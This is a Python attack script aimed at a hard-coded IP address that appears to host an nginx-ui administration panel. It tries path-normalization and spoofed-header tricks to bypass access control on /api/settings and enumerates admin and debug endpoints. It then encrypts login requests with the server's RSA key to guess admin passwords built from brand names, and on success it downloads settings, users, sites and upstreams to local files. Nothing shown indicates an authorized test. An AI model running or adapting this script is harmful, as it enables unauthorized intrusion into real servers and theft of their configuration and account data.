import json, re, ssl, time, base64, os, random, urllib.request, urllib.error

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126 Safari/537.36"}
BASE = "http://38.145.218.130:9000"
S = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))

def req(url, method="GET", headers=None, body=None, timeout=25, read=20000):
    h = dict(UA)
    if headers: h.update(headers)
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body); h.setdefault("Content-Type", "application/json")
        data = body.encode() if isinstance(body, str) else body
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        resp = S.open(r, timeout=timeout); return resp.status, dict(resp.headers), resp.read(read)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(read)
    except Exception as e:
        return 0, {}, ("ERR:" + repr(e)).encode()

st, hd, b = req(BASE + "/api/settings")
print("BASELINE403 headers:", json.dumps({k: v for k, v in hd.items()}))
print("baseline /api/settings ->", st, b[:140].decode("utf-8","replace").replace("\n"," "))

paths = ["/api/settings/", "/api//settings", "/api/./settings", "/api/settings%2f", "/api/settings%20",
         "/api/Settings", "/api/settings?x=1", "/settings", "/api/v1/settings", "/api/settings/.",
         "/api/settings%00", "/api/settings;", "/api/settings%2F..%2Fsettings", "//api/settings",
         "/api/../api/settings", "/api/settings.json", "/api/settingss", "/api/./settings/"]
for p in paths:
    st, hd, b = req(BASE + p); print("P", p, st, b[:100].decode("utf-8", "replace").replace("\n", " "))
    time.sleep(0.1)

hdrs = [
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "localhost"},
    {"Host": "localhost"},
    {"Host": "localhost:9000"},
    {"Host": "127.0.0.1"},
    {"X-Original-URL": "/api/settings"},
    {"X-Rewrite-URL": "/api/settings"},
    {"X-Forwarded-Prefix": "/api"},
    {"Authorization": "null"},
    {"Authorization": "undefined"},
    {"Authorization": "Bearer null"},
    {"Authorization": "0"},
    {"Authorization": "true"},
    {"Cookie": "_nginx_ui_secure_session_http=null"},
    {"Referer": BASE + "/", "Origin": BASE},
    {"X-Node-ID": "1"},
    {"X-Secure-Session-ID": "1"},
]
for h in hdrs:
    st, hd2, b = req(BASE + "/api/settings", headers=h)
    print("H", json.dumps(h), "->", st, b[:120].decode("utf-8", "replace").replace("\n", " "))
    time.sleep(0.1)

for m in ["OPTIONS", "HEAD", "PUT", "POST"]:
    st, hd2, b = req(BASE + "/api/settings", method=m, body=b"{}" if m in ("PUT", "POST") else None)
    print("M", m, "/api/settings ->", st, b[:120].decode("utf-8", "replace").replace("\n", " "))

try:
    st, hd2, b = req(BASE + "/api/events", headers={"Accept": "text/event-stream"}, timeout=4, read=4000)
    print("SSE /api/events ->", st, json.dumps({k: v for k, v in hd2.items()}), b[:300].decode("utf-8", "replace").replace("\n", " "))
except Exception as e:
    print("SSE err", repr(e))
try:
    st, hd2, b = req(BASE + "/api/upstream/availability_ws", headers={
        "Connection": "Upgrade", "Upgrade": "websocket", "Sec-WebSocket-Version": "13",
        "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ=="}, timeout=4, read=1000)
    print("WS /api/upstream/availability_ws ->", st, json.dumps({k: v for k, v in hd2.items()}), b[:200])
except Exception as e:
    print("WS err", repr(e))

eps = ["/api/install", "/api/install/", "/api/debug/requests", "/api/debug/requests/1", "/api/debug/request-trace",
       "/api/debug/request_trace", "/api/debug/traces", "/api/debug/trace", "/api/nginx/status", "/api/nginx/test",
       "/api/nginx/reload", "/api/nginx/config", "/api/nginx/configuration", "/api/sites", "/api/streams",
       "/api/certs", "/api/users", "/api/analytic", "/api/analytic/nodes", "/api/node", "/api/nodes",
       "/api/upstreams", "/api/user", "/api/settings", "/api/tokens", "/api/api-tokens", "/api/settings/reload",
       "/api/auth", "/api/user/2fa", "/api/llm", "/api/llm/test", "/api/version",
       "/api/nginx/status/", "/api/events", "/api/upstream/availability_ws"]
for p in eps:
    st, hd2, b = req(BASE + p, read=200)
    print("E", p, st, b[:80].decode("utf-8", "replace").replace("\n", " "))
    time.sleep(0.05)

def der_parse(data, i=0):
    tag = data[i]; i += 1
    l = data[i]; i += 1
    if l & 0x80:
        nb = l & 0x7f; l = int.from_bytes(data[i:i+nb], "big"); i += nb
    return tag, data[i:i+l], i+l

def parse_rsa_pubkey(pem):
    body = "".join(l for l in pem.strip().splitlines() if not l.startswith("-"))
    der = base64.b64decode(body)
    tag, seq, _ = der_parse(der, 0)
    t1, nb, i = der_parse(seq, 0)
    n = int.from_bytes(nb, "big")
    t2, eb, j = der_parse(seq, i)
    e = int.from_bytes(eb, "big")
    return n, e

def rsa_pkcs1v15(pem, msg_bytes):
    n, e = parse_rsa_pubkey(pem)
    k = (n.bit_length() + 7) // 8
    ps_len = k - 3 - len(msg_bytes)
    ps = bytes(random.randint(1, 255) for _ in range(ps_len))
    em = b"\x00\x02" + ps + b"\x00" + msg_bytes
    c = pow(int.from_bytes(em, "big"), e, n)
    return base64.b64encode(c.to_bytes(k, "big")).decode()

st, hd, b = req(BASE + "/api/crypto/public_key", "POST", body={"timestamp": int(time.time()), "fingerprint": "probe-fp-e"})
pk = json.loads(b).get("public_key")
print("pubkey", st, pk[:50].replace("\n", " "))

def login(u, p):
    body = json.dumps({"encrypted_params": rsa_pkcs1v15(pk, json.dumps({"name": u, "password": p}).encode())})
    st, hd2, b2 = req(BASE + "/api/login", "POST", headers={"Content-Type": "application/json"}, body=body)
    print(f"LOGIN {u}/{p} -> {st} {b2[:160].decode('utf-8','replace').replace(chr(10),' ')}")
    return st, b2

cands = [("admin", "muxla"), ("admin", "mux.la"), ("admin", "hotkey"), ("admin", "hotkey.top"),
         ("admin", "1keys"), ("admin", "1keys.ai"), ("admin", "harmonysteep"), ("admin", "apikey.im"),
         ("admin", "Muxla@2026"), ("admin", "muxla2026")]
tok = None
for i, (u, p) in enumerate(cands):
    st, b2 = login(u, p)
    if st == 429:
        print("RATE LIMITED at attempt", i + 1); break
    if st == 200:
        tok = json.loads(b2).get("token")
        print("TOKEN", str(tok)[:80]); break
    time.sleep(0.3)

if tok:
    H = {"Authorization": tok}
    for p2 in ["/api/settings", "/api/nginx/status", "/api/sites", "/api/streams", "/api/users", "/api/upstreams", "/api/debug/requests", "/api/analytic", "/api/node", "/api/nodes"]:
        st, hd2, b2 = req(BASE + p2, headers=H)
        print(f"AUTH {p2} -> {st} len={len(b2)} :: {b2[:500].decode('utf-8','replace').replace(chr(10),' ')}")
        time.sleep(0.2)
    for nm, p2 in [("settings", "/api/settings"), ("sites", "/api/sites"), ("users", "/api/users"), ("streams", "/api/streams"), ("upstreams", "/api/upstreams")]:
        st, hd2, b2 = req(BASE + p2, headers=H, read=500000)
        open("e_" + nm + ".json", "wb").write(b2)
        print("SAVED", nm, st, len(b2))
else:
    print("no token")
